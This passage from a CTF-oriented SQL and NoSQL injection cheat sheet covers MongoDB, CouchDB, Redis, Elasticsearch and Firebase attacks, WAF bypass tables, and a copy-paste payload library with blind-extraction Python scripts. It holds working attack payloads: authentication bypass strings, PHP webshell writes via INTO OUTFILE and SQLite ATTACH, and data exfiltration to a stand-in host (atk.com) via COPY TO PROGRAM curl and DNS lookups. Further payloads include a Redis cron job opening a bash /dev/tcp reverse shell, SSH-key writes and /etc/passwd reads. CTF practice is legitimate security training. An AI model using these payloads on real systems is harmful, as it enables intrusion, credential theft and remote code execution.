| Rails ActiveRecord | `Model.where("name = '#{p}'")`, `find_by_sql`, `order(p)`, `pluck(p)`, `select(p)` |
| Django ORM      | `.extra(where=[p])`, `.raw(p)`, `RawSQL(p)`, `.annotate(F(p))` |
| Sequelize       | `sequelize.query(p)`, raw with `:replacements`, attribute name injection in `findOne({where:{[p]:1}})` |
| Hibernate (Java)| `createQuery(p)` with string concat                          |
| GORM (Go)       | `db.Raw(p)`, `db.Where(p)`                                   |
| SQLAlchemy      | `.execute(text(p))`, `.from_statement(text(p))`              |
| TypeORM         | `query(p)`, `find({where: p})` with attribute injection      |

**ORM order-by injection** is the modern CTF gold (sort param goes into `ORDER BY <user>` which can't be parameterized):

```
sort=(CASE WHEN (SELECT SUBSTR(password,1,1) FROM users LIMIT 1)='a' THEN id ELSE name END)
sort=(SELECT IF(... ,SLEEP(5),0))
```

---

## 11. Advanced techniques

### 11.1 SQL truncation (MySQL strict-off)

`username` column is `VARCHAR(20)`. Insert `admin                     x`. MySQL silently truncates to `admin`. Now login as `admin` matches your row, but auth uses your password.

### 11.2 Magic-quote / addslashes bypass

Multibyte (GBK, big5, sjis):

```
%bf%27 -- %bf escapes the backslash from addslashes, leaving '
```

### 11.3 Mass-assignment + SQL

`update users set <user-controlled-key>=<user-value> where id=...` — set `password='abc' WHERE id=1; -- ` etc.

### 11.4 SQL via XML / JSON path

```sql
JSON_EXTRACT(data,'$.x') WHERE JSON_VALUE(...)='<inject>'
```

### 11.5 Insert-based blind via duplicate-key

```sql
INSERT INTO log(msg) VALUES('a'),(<query>)         -- column count mismatch error leaks
```

### 11.6 Polyglot for multiple DBMSes

```
';SELECT/*!50000pg_sleep*//*!00000(5)*/-- -
```

(Combines MySQL inline comments with Postgres function — only one DB will execute.)

---

# PART B — NoSQL INJECTION

---

## 12. The mental model

NoSQLi is *not* one bug class — it's a family:

- **Operator injection** (MongoDB): inject `$ne`, `$gt`, `$regex` operators into JSON/array params → auth bypass, blind exfil.
- **JavaScript injection** (MongoDB `$where`/`$function`): server runs your JS → blind exfil + sometimes RCE if server-side JS reaches `child_process`.
- **JSON-payload manipulation**: redefine query semantics by altering the JSON shape (array vs object, nested keys).
- **Query-syntax injection**: CouchDB Mango, Elastic DSL, Redis commands smuggled via CRLF, Cassandra CQL injection.
- **Server-side JS RCE** (CouchDB `_design` map, MongoDB `$function`, Redis `EVAL`).

---

## 13. Detection — per DB

### 13.1 Universal probes (operator injection)

Send each as a parameter — same fields you'd test for SQLi:

```
login=admin&password=admin                  baseline
login[$ne]=&password[$ne]=                  array-syntax (PHP, Express bodyParser deep)
login=admin&password[$ne]=                  password bypass
login=admin&password[$regex]=^a             regex existence
login[$ne]=null&password[$ne]=null
{"login":{"$ne":null},"password":{"$ne":null}}   JSON
{"login":"admin","password":{"$gt":""}}
{"username":"admin","$where":"this.password.length>0"}
{"username":"admin","password":{"$regex":"^a","$options":"i"}}
```

**Behaviour markers:**
- Login succeeds without correct password → operator injection (Mongo).
- Different response shape with `[$ne]` vs `=x` → param parser treats `[$ne]` as object.
- Time diff when injecting `$where:"sleep(5000)||true"` → `$where` JS exec.

### 13.2 Fingerprint table

| Probe                              | DB                          |
|------------------------------------|-----------------------------|
| `[$ne]`/`[$gt]` operators work     | MongoDB                     |
| `$regex` accepted                  | MongoDB                     |
| `$where` runs JS                   | MongoDB                     |
| `?startkey=`/`?endkey=` work       | CouchDB views               |
| `_design/`, `_all_docs`            | CouchDB                     |
| Boolean DSL `query_string`         | Elasticsearch               |
| `script` field in body             | Elasticsearch (Painless RCE risk) |
| `EVAL`/`EVALSHA` returned          | Redis                       |
| CRLF in cmd                        | Redis (CRLF injection)      |
| Firebase REST `auth=`              | Firebase                    |
| `Content-Type: application/cbor`   | DynamoDB (sometimes)        |

### 13.3 Error fingerprint

| Error fragment                            | DB                |
|-------------------------------------------|-------------------|
| `MongoError`, `CastError`                 | MongoDB           |
| `BSONObj size`                            | MongoDB           |
| `bad query: $regex`                       | MongoDB           |
| `couchdb` / `_id` / `Erlang error`        | CouchDB           |
| `parsing_exception` (Lucene)              | Elasticsearch     |
| `compile_error` Painless                  | Elasticsearch     |
| `WRONGTYPE Operation`                     | Redis             |
| `Permission_denied (Firebase)`            | Firebase rules    |

---

## 14. MongoDB — operator injection ⭐⭐⭐

### 14.1 Auth bypass via operator injection

```
POST /login
{"user":"admin","password":{"$ne":null}}
{"user":"admin","password":{"$ne":""}}
{"user":"admin","password":{"$ne":1}}
{"user":"admin","password":{"$gt":""}}
{"user":{"$in":["admin","root","administrator"]},"password":{"$ne":""}}
{"user":"admin","password":{"$regex":".*"}}
```

PHP/Express `?login[$ne]=&password[$ne]=` form-encoded equivalents:

```
login[$ne]=admin&password[$ne]=admin
login=admin&password[$gt]=
login=admin&password[$regex]=.*
```

### 14.2 Blind boolean via `$regex`

```
password[$regex]=^a
password[$regex]=^a.*
password[$regex]=^ab
...
```

200 = correct prefix, 401 = wrong. Walk char by char.

```
{"user":"admin","password":{"$regex":"^a"}}
{"user":"admin","password":{"$regex":"^b"}}
...
{"user":"admin","password":{"$regex":"^a[0-9a-f]"}}
```

### 14.3 Blind length

```
{"user":"admin","password":{"$regex":"^.{32}$"}}
```

Increment length until truthy.

### 14.4 `$where` JS injection ⭐⭐

When app passes `$where:"<user>"`, the server evals JS:

```
{"$where":"this.password.length>10"}
{"$where":"sleep(5000)"}                                 // time-based blind
{"$where":"this.password[0]=='a'"}
{"$where":"this.user=='admin'&&this.password.match(/^a/)"}
{"$where":"function(){ return this.password=='secret'; }"}
```

**Note:** Modern MongoDB ≥4.4 deprecates `$where` callable JS; replaced by `$function` (still JS, requires `javascriptEnabled`).

```
{"$expr":{"$function":{"body":"function(){return this.x>0;}","args":[],"lang":"js"}}}
```

### 14.5 `$function` / `$accumulator` server-side JS

Same engine — when reachable, RCE on the Mongo server *only* if `--noscripting` is off:

```
{"$function":{"body":"function(){ return require('child_process').execSync('id').toString(); }","args":[],"lang":"js"}}
```

Mongo's JS sandbox actually blocks `require('child_process')` since 2.x. But: when `$where`/`$function` runs in the *Node app's* eval (some apps do this incorrectly), you get full Node RCE → see §17.

### 14.6 Operator-injection on non-auth queries

```
GET /products?category[$ne]=xx&minPrice[$gt]=0
GET /products?sort[$natural]=-1
GET /products?filter[$where]=this.price<100
GET /products?fields[__proto__][polluted]=1   (prototype pollution chain — see §17)
```

### 14.7 Aggregation pipeline injection

When user controls a stage:

```
{"pipeline":[{"$match":{"user":"admin"}},{"$project":{"password":1}}]}
```

→ leak passwords from a non-passworded endpoint.

### 14.8 NoSQLi auth-bypass cheat (Express + Mongoose)

```javascript
User.findOne({username:req.body.username, password:req.body.password})
```

vulnerable. Send `{username:"admin", password:{$gt:""}}` → matches.

Fix is `mongo-sanitize` or `sanitize-html`. CTF often "fixes" with a regex that strips `$` but misses unicode `$` or `__proto__`.

---

## 15. CouchDB ⭐

**Auth bypass:** CouchDB Admin Party (no admin set) → `PUT /_users/...` directly. Look for `/_utils/` exposed.

**Mango query injection:**

```
POST /db/_find
{"selector":{"$or":[{"_id":{"$gt":null}}]}}            -- all docs
{"selector":{"password":{"$regex":"^a"}}}
```

**View map RCE (server-side JS) — historic, requires admin:**

```
PUT /db/_design/x
{"views":{"x":{"map":"function(doc){ require('child_process').exec('id'); emit(null,1); }"}}}
GET /db/_design/x/_view/x
```

Modern CouchDB sandboxes; pre-2.0 had pure-JS escape.

**Path-traversal in attachment fetch** — `/db/doc/attachment` with `..%2f`.

---

## 16. Redis ⭐⭐

Redis is unauthenticated by default in many setups → instant RCE if you can talk to it (via SSRF/gopher or direct).

**CRLF injection (Redis CRLF smuggling):**

When a user value lands in a `key`/`SET` command and contains `\r\n`, you can append commands:

```
key = "x\r\nCONFIG SET dir /var/spool/cron/\r\nCONFIG SET dbfilename root\r\nSAVE\r\n"
```

**RCE via SLAVEOF (master/slave module abuse) — Redis ≤5.0.5:**

```
SLAVEOF attacker.com 6379          # attacker runs rogue redis-server
MODULE LOAD ./exp.so
exp.exec "id"
```

**RCE via SSH key write (gopher SSRF or direct):**

```
flushall
config set dir /root/.ssh/
config set dbfilename "authorized_keys"
set x "\n\nssh-rsa AAAA... atk\n\n"
save
```

**RCE via cron job write:**

```
config set dir /var/spool/cron/
config set dbfilename root
set x "\n\n* * * * * bash -i >& /dev/tcp/atk/9999 0>&1\n\n"
save
```

**Lua sandbox escape (`EVAL`) — older Redis:**

```
EVAL "return io.popen('id'):read('*a')" 0
```

Modern Redis blocks `io`, but custom RedisModule loads expose it.

---

## 17. Elasticsearch ⭐⭐

**Query injection via Lucene DSL:**

```
q=admin AND password:"a"*
q=password:/a.*/
```

**Painless script RCE — historic, intended sandbox bypass:**

```
POST /_search
{"query":{"script":{"script":{"source":"java.lang.Runtime.getRuntime().exec('id')","lang":"painless"}}}}
```

ES 7.x sandboxes Painless; pre-5.x Groovy script was full RCE.

**`groovy` script (CVE-2014-3120 / 2015-1427):**

```
{"script":"java.lang.Math.class.forName('java.lang.Runtime').getRuntime().exec('id').text"}
```

**Search-template injection** when user controls Mustache template body.

**`_msearch` mass exfil** when API is partially open.

---

## 18. Firebase ⭐

**Anonymous Firestore/RTDB:**

Replace `firebase-realtime-db.firebaseio.com/secrets.json` → if rules `".read":true`, full DB dump.

```
curl https://target.firebaseio.com/.json
curl https://target.firebaseio.com/users.json
```

**`auth=` token injection** when `?auth=<jwt>` is constructable.

**Firestore rules bypass via wildcard read:**

```javascript
allow read: if request.auth.uid != null;
```

Sign up an account → read all docs.

---

## 19. Cassandra / DynamoDB ⭐

- **Cassandra CQL**: behaves like SQL — same techniques. No JOIN, no UNION (mostly). Comments `--`.
- **DynamoDB**: PartiQL queries (`SELECT * FROM Table WHERE ...`) introduced sql-like injection. Operator injection via SDK `ExpressionAttributeValues`.

---

## 20. JSON injection patterns (cross-DB)

### 20.1 Operator smuggling

```
{"role":"user","role":"admin"}                  # last-wins parsers (JSON spec ambiguous)
{"role":"admin","role":"user"}                  # first-wins parsers
```

Send both — different parsers between WAF and app → bypass.

### 20.2 Prototype pollution → query manipulation

```
{"__proto__":{"isAdmin":true}}                 # Express
{"constructor":{"prototype":{"isAdmin":true}}}
```

Pollute global `Object.prototype.isAdmin=true` → all later checks return true.

### 20.3 Array/object confusion

```
?username=admin          → string
?username[]=admin        → array  → mongoose may handle differently → operator injection
?username[$ne]=x         → object → operator injection
```

### 20.4 Type-juggle around equality

Some Mongo drivers convert `"1"` and `1` differently — submit ID as number when expected as string, etc.

---

## 21. Server-side JS RCE (the NoSQLi crown jewel)

When `$where` or `$function` runs in **app code** instead of Mongo (some apps do `eval(req.query.q)` thinking it's Mongo-only):

```
{"$where":"global.process.mainModule.require('child_process').execSync('id').toString()"}
{"$where":"this.constructor.constructor('return process')().mainModule.require('child_process').execSync('id')"}
```

CouchDB old `_design/map`:

```
function(doc){ var x=require('child_process').execSync('id').toString(); emit(x,1); }
```

Redis Lua escape (older):

```
EVAL "local p = io.popen('id'); return p:read('*a')" 0
```

---

## 22. NoSQLi WAF / sanitizer bypass

| Sanitizer            | Bypass                                                       |
|----------------------|--------------------------------------------------------------|
| `mongo-sanitize` (strips `$` and `.`) | Use Unicode `＄`(U+FF04) if app double-decodes; nest in arrays |
| `mongoose` schema strict | Send unknown keys still routed through `$set` if app `.findOneAndUpdate(.., req.body)` |
| Regex `^\$` denylist | `$` literal, `[$`character escape variants            |
| `req.body` keys only inspected | move payload to `req.query`, `req.headers`, or array index `?role[0]=...` |
| Body parser `json` only | switch `Content-Type: application/x-www-form-urlencoded` with `role[$ne]=x` |
| JSON schema validator | hide `$ne` inside an unvalidated nested property             |
| `express-mongo-sanitize` | hides in headers/cookies/query (often unsanitized)       |

---

# PART C — Combined

---

## 23. Recent hard-CTF SQLi/NoSQLi archetypes (2023–2026)

What "hard SQLi/NoSQLi" actually looks like in modern HTB/PicoCTF/DiceCTF/SekaiCTF/N1CTF/0CTF/RealWorldCTF events:

1. **Stacked Postgres SQLi → `COPY FROM PROGRAM` RCE**, behind a WAF that strips `;` but you smuggle via `\;` or unicode `;`.
2. **MySQL UNION blind** where output is 302-redirected — only `Set-Cookie` header reveals 1 bit; binary-search via cookie length.
3. **SQLite blind** with no `SLEEP` — use `randomblob(N)` CPU sleep + `CASE` ternary; tune N for the box.
4. **MSSQL stacked → `xp_dirtree` OOB** for blind exfil; DNS Collaborator captures char-by-char.
5. **Oracle XXE-style via `utl_inaddr` DNS exfil**, no UNION possible because cols-mismatch.
6. **MongoDB `$where` time-based blind** where filter only blocks `$ne` but allows `$where` JS — `sleep(N)` ternary on password chars.
7. **Mongo aggregation pipeline injection** — user controls one `$project` stage → leak fields the app intended to redact.
8. **Express `mongo-sanitize` bypass** via `_proto_` (single underscore, not picked up by regex) → prototype pollution → admin route accessible.
9. **GraphQL → Mongo `$or`** smuggle through nested filter object.
10. **ORM order-by injection (Rails/Django)** — sort param goes to `ORDER BY` → CASE-WHEN sleep oracle.
11. **CouchDB Admin Party** (default unauth admin) via SSRF — read `_users/_design/_auth` for password hashes.
12. **Elasticsearch `query_string` Lucene injection** → leak indices and `_source` of admin index.
13. **Redis SSRF → SSH key write** via gopher (shared with SSRF cheatsheet).
14. **Postgres `dblink` blind OOB** — superuser-less, but `dblink_send_query` calls out to attacker.
15. **MSSQL WAF blocks `--` and `/* */`** → use `;%00` and `IF (1=1, '', '')` ternary obfuscation.
16. **DNS rebinding to Mongo** unauthenticated localhost — SSRF chain.
17. **CSV import → Postgres COPY FROM** with CSV row-injection containing `\.` (Postgres end-of-data marker) → query smuggling.
18. **Postgres `JSONB` operator injection** via `?` `@>` containment with crafted JSON.
19. **MariaDB JSON functions** — `JSON_EXTRACT`/`JSON_OVERLAPS` SQLi when path is user-controlled.
20. **NoSQLi → Webhook callback → SSRF chain** (challenges combining bug classes for max points).

---

## 24. Tools

| Tool             | Use                                                              |
|------------------|------------------------------------------------------------------|
| **sqlmap**       | First-pass SQLi automation. `--level 5 --risk 3 --random-agent --tamper=between,space2comment`. Read its output, don't blind-trust. |
| **NoSQLMap**     | Mongo/Couch fuzzing.                                             |
| **mongoaudit**   | Mongo enumeration.                                               |
| **jSQL Injector**| Java GUI — sometimes finds chains sqlmap misses.                 |
| **sqlninja**     | MSSQL-focused, xp_cmdshell automation.                           |
| **BBQSQL**       | Pure blind boolean/time blind, Python.                           |
| **Ghauri**       | sqlmap alternative, newer.                                       |
| **Burp Intruder**| Manual char-by-char blind extraction with grep extraction.       |
| **Burp SQLiPy**  | Inline tamper rules.                                             |
| **Gopherus**     | Generate Redis/MySQL/PG gopher payloads (SSRF chain).            |
| **interactsh-client** | OOB DNS/HTTP callback for blind.                            |
| **PayloadsAllTheThings/SQL Injection** | Payload library reference.                |
| **HackTricks /pentesting-web/sql-injection** | Same content, different framing.    |
| **PayloadsAllTheThings/NoSQL Injection** | NoSQLi payloads.                        |

Manual ~> sqlmap for hard CTF (WAF tuning is critical), but always run sqlmap once as a sanity check (especially with `--tamper`).

---

## 25. Decision tree (top-down per challenge)

```
Reflected param meets DB?
├─ NO  → not SQLi/NoSQLi
└─ YES → throw {'} -- {1} {1'} {1\\} {1-0} {1/0} {1' AND '1'='1} {1' AND '1'='2}
         ↓
         Diff in response → confirmed.
         ↓
         JSON body / array params accepted?
         ├─ YES (operator $ne works) → NoSQLi → §14
         │   ↓ {$where} runs JS? → blind time / RCE
         └─ NO → SQLi
                 ↓
                 Fingerprint DB (§1.4 / §2)
                 ↓
                 Channel?
                 ├─ in-band reflection → UNION (§4.1)
                 ├─ error reflected → error-based (§4.2)
                 ├─ truthy/falsy diff → blind boolean (§4.3)
                 ├─ time diff only → blind time (§4.4)
                 └─ none → OOB DNS (§4.5)
                 ↓
                 WAF? → §6 bypass tables
                 ↓
                 Got data → enumerate schema → exfil flag table / user table
                 ↓
                 Flag in DB? done.
                 Need RCE/file? → §7/§8
                 No privileges? → JWT-secret leak, hash crack, ATO, debug-pin chain
                 Still stuck → re-fingerprint, try ORM-specific (§10), header smuggle (§9)
```

---

## 26. Defense → bypass quick map

| Defense                                   | Bypass                                                       |
|-------------------------------------------|--------------------------------------------------------------|
| Prepared statements (correct)             | Move to non-prepared sinks (ORDER BY, LIMIT, table/col names) |
| Regex `[\'\";]`                          | hex/CHAR()/dollar-quoting/JSON path                          |
| WAF generic                               | comment splits, HPP, JSON nesting, header injection           |
| `mysql_real_escape_string`                | GBK multibyte, numeric context, second-order                  |
| Whitelisted column-name only              | sub-query within whitelist (`(SELECT col)`)                   |
| `mongo-sanitize`                          | `_proto_` (single _), unicode `$`, headers/cookies            |
| `bcrypt` password (no SQLi in password)   | usually still vuln in *email* / *userid* param                |
| Read-only DB user                         | still UNION-leak; RCE via file write may be blocked → pivot   |
| Stored proc-only                          | proc params often unparameterized → SQLi inside proc          |
| `parameterized` ORM                       | dynamic ORDER BY / GROUP BY / table-name still injectable     |

---

## 27. Payload library (copy-paste)

### 27.1 SQL detection one-liners

```
1'
1"
1\\
1`
1 OR 1=1
1 AND 1=1
1 AND 1=2
1 AND SLEEP(5)
1) AND SLEEP(5)-- -
1') AND SLEEP(5)-- -
1)) AND SLEEP(5)-- -
'-1' UNION SELECT NULL-- -
') AND 1=convert(int,@@version)-- -
1; SELECT pg_sleep(5)-- -
```

### 27.2 MySQL UNION enum

```
' UNION SELECT NULL,GROUP_CONCAT(table_name),NULL FROM information_schema.tables WHERE table_schema=database()-- -
' UNION SELECT NULL,GROUP_CONCAT(column_name),NULL FROM information_schema.columns WHERE table_name='users'-- -
' UNION SELECT NULL,GROUP_CONCAT(username,0x3a,password SEPARATOR 0x0a),NULL FROM users-- -
' UNION SELECT NULL,LOAD_FILE('/etc/passwd'),NULL-- -
' UNION SELECT '<?php system($_GET[0]);?>',NULL,NULL INTO OUTFILE '/var/www/html/s.php'-- -
```

### 27.3 MySQL error-based

```
' AND extractvalue(1,concat(0x7e,(SELECT @@version)))-- -
' AND updatexml(1,concat(0x7e,(SELECT GROUP_CONCAT(table_name) FROM information_schema.tables WHERE table_schema=database())),1)-- -
' AND (SELECT 1 FROM(SELECT COUNT(*),CONCAT((SELECT database()),FLOOR(RAND(0)*2))x FROM information_schema.tables GROUP BY x)a)-- -
' AND exp(~(SELECT * FROM (SELECT user())x))-- -
```

### 27.4 MySQL blind boolean (bit-by-bit)

```
' AND ASCII(SUBSTR((SELECT password FROM users LIMIT 1),1,1))&1=1-- -
' AND ASCII(SUBSTR((SELECT password FROM users LIMIT 1),1,1))&2=2-- -
' AND ASCII(SUBSTR((SELECT password FROM users LIMIT 1),1,1))&4=4-- -
' AND ASCII(SUBSTR((SELECT password FROM users LIMIT 1),1,1))&8=8-- -
... (and &16,32,64,128)
```

### 27.5 MySQL blind time

```
' AND IF((SELECT SUBSTR(password,1,1) FROM users LIMIT 1)='a',SLEEP(5),0)-- -
' AND IF(ASCII(SUBSTR((SELECT password FROM users LIMIT 1),1,1))>96,SLEEP(5),0)-- -
' AND BENCHMARK(5000000,MD5(0x41))-- -
```

### 27.6 Postgres

```
'; SELECT pg_sleep(5)-- -
' AND CAST((SELECT version()) AS INT)-- -
' UNION SELECT NULL,string_agg(table_name,',') FROM information_schema.tables-- -
'; COPY (SELECT '') TO PROGRAM 'curl atk.com/?$(id|base64 -w0)'-- -
'; CREATE TABLE x(o text); COPY x FROM PROGRAM 'id'; SELECT o FROM x-- -
```

### 27.7 MSSQL

```
'; WAITFOR DELAY '0:0:5'-- -
'; EXEC xp_cmdshell 'whoami'-- -
' UNION SELECT NULL,@@version-- -
' AND 1=convert(int,@@version)-- -
'; DECLARE @q VARCHAR(8000); SET @q=(SELECT TOP 1 password FROM users)+'.atk.com'; EXEC('master..xp_dirtree "\\'+@q+'\share"')-- -
```

### 27.8 Oracle

```
' AND 1=ctxsys.drithsx.sn(1,(SELECT banner FROM v$version WHERE rownum=1))-- -
' AND utl_inaddr.get_host_address((SELECT user FROM dual)||'.atk.com')-- -
' UNION SELECT NULL,banner FROM v$version-- -
' AND 1=DBMS_PIPE.RECEIVE_MESSAGE(('a'),5)-- -
```

### 27.9 SQLite

```
' UNION SELECT NULL,sql FROM sqlite_master-- -
' AND CASE WHEN (substr((SELECT password FROM users LIMIT 1),1,1)='a') THEN randomblob(100000000) ELSE 0 END-- -
'; ATTACH DATABASE '/var/www/html/s.php' AS p; CREATE TABLE p.exp(c TEXT); INSERT INTO p.exp VALUES('<?php system($_GET[0]);?>')-- -
```

### 27.10 Authentication bypass omnibus

```
admin'-- -
admin'#
admin'/*
admin"-- -
admin' OR '1'='1
admin' OR 1=1-- -
' OR ''='
') OR ('1'='1
') OR 1=1-- -
admin') OR ('1'='1'-- -
admin')) OR (('1'='1
" OR ""="
' OR 'x'='x
admin' OR 'a'='a'-- -
' UNION SELECT 'admin','5f4dcc3b5aa765d61d8327deb882cf99'-- -
admin'||'1
admin' AND 1=0 UNION SELECT 1,'admin',(SELECT '5f4dcc3b5aa765d61d8327deb882cf99')-- -
```

### 27.11 WAF bypass omnibus (MySQL)

```
SeLeCt
SE/**/LECT
SE%0bLECT
%53%45%4c%45%43%54
UN%a0ION%a0SELECT
1/*!50000UNION*/SELECT
1)UNION(SELECT(1),(2),(3))
1 OR id LIKE 1
1+OR+1=1
'/**/OR/**/'1'='1
'%23%0aOR%23%0a'1'='1
0e1 OR true
%bf%27 OR 1=1-- -      (GBK)
1 UNION (SELECT * FROM (SELECT 1)a JOIN (SELECT 2)b JOIN (SELECT 3)c)
```

### 27.12 MongoDB NoSQLi omnibus

```
login[$ne]=&password[$ne]=
login=admin&password[$ne]=
{"login":"admin","password":{"$ne":null}}
{"login":"admin","password":{"$gt":""}}
{"login":{"$in":["admin","root"]},"password":{"$ne":""}}
{"login":"admin","password":{"$regex":"^a"}}
{"login":"admin","password":{"$regex":"^a.*","$options":"i"}}
{"$where":"sleep(5000)&&true"}
{"$where":"this.password.length==32"}
{"$where":"this.user=='admin'&&this.password.match(/^a/)"}
{"$or":[{"user":"admin"}]}
{"user":"admin","password":{"$where":"return true"}}
{"login":"admin","password":{"$expr":{"$function":{"body":"function(){return true}","args":[],"lang":"js"}}}}
```

### 27.13 Mongo blind char-by-char extraction (regex prefix sweep)

```
for c in printable:
  POST /login {"user":"admin","password":{"$regex":"^"+known+c}}
  if status==200: known+=c
```

Python skeleton:

```python
import requests, string
known=""
chars=string.printable
while True:
    for c in chars:
        r=requests.post(URL,json={"user":"admin","password":{"$regex":"^"+known+c}})
        if "Welcome" in r.text:
            known+=c
            print(known)
            break
    else: break
```

### 27.14 SQL blind extraction skeleton

```python
import requests, string
def ok(p):
    r=requests.get(URL,params={"id":f"1' AND ({p})-- -"})
    return "Welcome" in r.text          # truthy marker
data=""
for i in range(1,33):
    lo,hi=32,127
    while lo<hi:
        mid=(lo+hi)//2
        if ok(f"ASCII(SUBSTR((SELECT password FROM users LIMIT 1),{i},1))>{mid}"): lo=mid+1
        else: hi=mid
    data+=chr(lo); print(data)
```

### 27.15 sqlmap one-liners

```
sqlmap -u 'http://x/?id=1' --batch --random-agent --level 5 --risk 3
sqlmap -u 'http://x/?id=1' --tamper=between,space2comment,equaltolike --proxy http://127.0.0.1:8080
sqlmap -r req.txt --batch --dbms=mysql --technique=BT --tamper=randomcase
sqlmap -r req.txt --batch --os-shell                          # try RCE
sqlmap -r req.txt --batch --file-read=/etc/passwd
sqlmap -r req.txt --batch --dump -D ctf -T users
sqlmap -r req.txt --batch --skip-waf-detection --csrf-token=csrf --csrf-url=http://x/login
```

### 27.16 Gopher Redis (for SSRF→Redis→SSH key)

```
gopher://10.0.0.5:6379/_*1%0d%0a$8%0d%0aflushall%0d%0a*3%0d%0a$3%0d%0aset%0d%0a$1%0d%0ax%0d%0a$58%0d%0a%0a%0assh-rsa AAAAB3Nz...%0a%0a%0d%0a*4%0d%0a$6%0d%0aconfig%0d%0a$3%0d%0aset%0d%0a$3%0d%0adir%0d%0a$11%0d%0a/root/.ssh/%0d%0a*4%0d%0a$6%0d%0aconfig%0d%0a$3%0d%0aset%0d%0a$10%0d%0adbfilename%0d%0a$15%0d%0aauthorized_keys%0d%0a*1%0d%0a$4%0d%0asave%0d%0a
```

(See SSRF cheatsheet for full Redis gopher arsenal.)

### 27.17 ORM order-by injection

```
?sort=(CASE WHEN (SUBSTR((SELECT password FROM users LIMIT 1),1,1)='a') THEN id ELSE name END)
?sort=(SELECT IF(SUBSTR((SELECT password FROM users LIMIT 1),1,1)='a',SLEEP(5),0))
?sort=id,(SELECT 1 FROM (SELECT SLEEP(5))x)
```

---

## 28. Pre-attack recon checklist (run on every challenge)

1. **Identify reflection** — random string echo first.
2. **List every parameter source** — body, query, path, JSON, headers, cookies. Test ALL.
3. **Polyglot probes** (§1.1, §13.1) per parameter.
4. **Error vs no-error response** — diff between baseline / `'` / `\` / `1/0`.
5. **Fingerprint DB** via error or version probe.
6. **Pick channel** — UNION → error → boolean → time → OOB.
7. **Check WAF** by hammering keywords (`UNION`, `SLEEP`, `SELECT`) — if 403, pick bypass set.
8. **Check stacked-query support** — most CTF servers leave it on.
9. **Enumerate schema** → look for `flag`/`secret`/`admin`-named tables/cols.
10. **Look for source** — sqlite/php-info/.git/.env exposed → maps query directly.
11. **Header sources** — User-Agent, X-Forwarded-For, Referer often logged unparam.
12. **JSON vs form-encoded** — switching content type can move past WAF rule sets.

---

## 29. One-request fingerprint spray (when blind on DB)

Send this single payload — whichever side-effect manifests tells you the DB:

```
?id=1) OR (SELECT CASE WHEN ASCII('A')=65
  THEN (SELECT SLEEP(5)) END FROM (SELECT 1)x)-- -

?id=1) OR (SELECT CASE WHEN ASCII('A')=65
  THEN pg_sleep(5) END)-- -

?id=1)' AND 'a'=(SELECT CASE WHEN ASCII('A')=65
  THEN (SELECT TOP 1 'a') END FROM master..syslogins)-- -
```

Or use Burp Intruder against a known table of:

```
SLEEP(5)
pg_sleep(5)
WAITFOR DELAY '0:0:5'
DBMS_PIPE.RECEIVE_MESSAGE(('a'),5)
randomblob(100000000)
sleep(5)                       # ClickHouse
```

Whichever delays the response wins. Drop it.

---

## 30. Common gotchas & one-liners

- `--` in MySQL needs a trailing space/newline (`-- -` is the canonical form).
- `#` is a valid MySQL comment and survives URL contexts where `--` mangles.
- Postgres `'` doubling (`''`) is treated as escaped quote — sometimes useful for *creating* injections.
- MySQL `'a' 'b'` (no operator) = `'ab'` — useful for keyword splits without `+`/`CONCAT`.
- `0x...` hex literals are case-insensitive and bypass *all* quote filters.
- `CHAR(97,100,109,105,110)` builds `admin` without quotes (per-DB function: `CHR()` on Postgres/Oracle).
- `INFORMATION_SCHEMA` works on MySQL/MariaDB/Postgres/MSSQL/Snowflake. Doesn't exist on Oracle/SQLite.
- `LIMIT 1 OFFSET n` works on MySQL/Postgres/SQLite. Use `TOP n` on MSSQL, `ROWNUM` on Oracle.
- `GROUP_CONCAT` is MySQL/SQLite only; Postgres uses `string_agg`, Oracle `LISTAGG`, MSSQL `STRING_AGG` (≥2017) or `STUFF + FOR XML PATH`.
- `LIKE` is case-insensitive on MySQL by default — useful for case-blind extraction.
- MongoDB ≥4.2 needs `--enableEval` flag for `$where` JS — many CTF Mongos still allow it.
- Mongo `_id` is `ObjectId` — when injecting in `_id` field, must use `{$oid: "..."}` JSON form.
- Express body-parser parses `?a[b]=c` → `{a:{b:'c'}}` — that's the door to `[$ne]`.
- Some sanitizers strip top-level `$` keys but recurse only one level — nest deeper.
- Time-based blind: always re-run each probe 2-3× to denoise.
- Status code is often a binary oracle on its own (200 vs 500) — no need to grep body.
- When `'` is filtered but the param is numeric, you don't need it at all — `1 OR 1=1`.
- JWT `none` algo and `kid` SQLi (`kid="../../../dev/null"`) are tangential auth-bypass paths often paired with SQLi in CTF.
- Always try `username=admin&password=admin` and `admin:admin` once. Sometimes that's the answer.
- Burp Repeater + "Match and Replace" with the canonical sleep payload makes blind extraction 5× faster.
- For MongoDB, send body as both `application/json` AND `application/x-www-form-urlencoded` (`[$ne]` syntax) — one will work, one won't depending on parser.
- Postgres stacked queries terminate with `;` — but `--` line comments swallow subsequent stages; use `/* */` blocks instead.

---

## 31. Sources / further reading (keep offline)

- PayloadsAllTheThings/SQL Injection — comprehensive payload list per DB.
- PayloadsAllTheThings/NoSQL Injection — Mongo/Couch payloads.
- HackTricks /pentesting-web/sql-injection — same content, alt framing + DB-specific RCE.
- HackTricks /pentesting-web/nosql-injection.
- PortSwigger Web Security Academy — SQLi (15 labs) + NoSQLi (5 labs).
- sqlmap docs — tamper script catalog; read all of them once.
- OWASP Cheat Sheets — SQL Injection Prevention, NoSQL.
- Orange Tsai's research on second-order, parser-confusion SQLi.
- Black Hat: "Practical NoSQL Injection" — Petko Petkov / Ben Sadeghipour talks.
- Vickie Li / James Kettle blogs.
- sqlmap GitHub `tamper/` directory — every tamper is a documented bypass technique.
- gopherus GitHub — Redis/Memcached/MySQL/PG gopher gen.
- DefCon 23 "NoSQL, No Injection?" — Aviv Ron et al.
- HackTheBox archives — search "blind sqli", "mongo NoSQL", "postgres rce", "ssrf gopher redis".

---

**Print this. Drill the §1 / §2 probes + §25 decision tree until you can fingerprint in <30 seconds. Hard SQLi = the same DB you already know, behind one more filter layer + one harder channel. Hard NoSQLi = the same Mongo you already know, with the sanitizer that *almost* works.**
